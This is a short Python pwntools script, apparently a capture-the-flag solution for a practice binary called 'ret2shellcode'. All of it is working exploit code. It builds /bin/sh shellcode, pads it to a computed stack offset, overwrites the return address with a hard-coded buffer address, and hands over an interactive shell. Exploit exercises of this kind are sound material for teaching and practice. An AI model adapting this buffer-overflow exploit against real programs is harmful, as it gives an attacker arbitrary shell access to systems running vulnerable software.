from pwn import *

buf2_addr  = 0x0804a080
shellcode = asm(shellcraft.sh())
offset = 0x6c + 4
shellcodepad = shellcode + (offset-len(shellcode))*b'A'
sh = process('./ret2shellcode')
sh.sendline(shellcodepad + p32(buf2_addr))
sh.interactive()

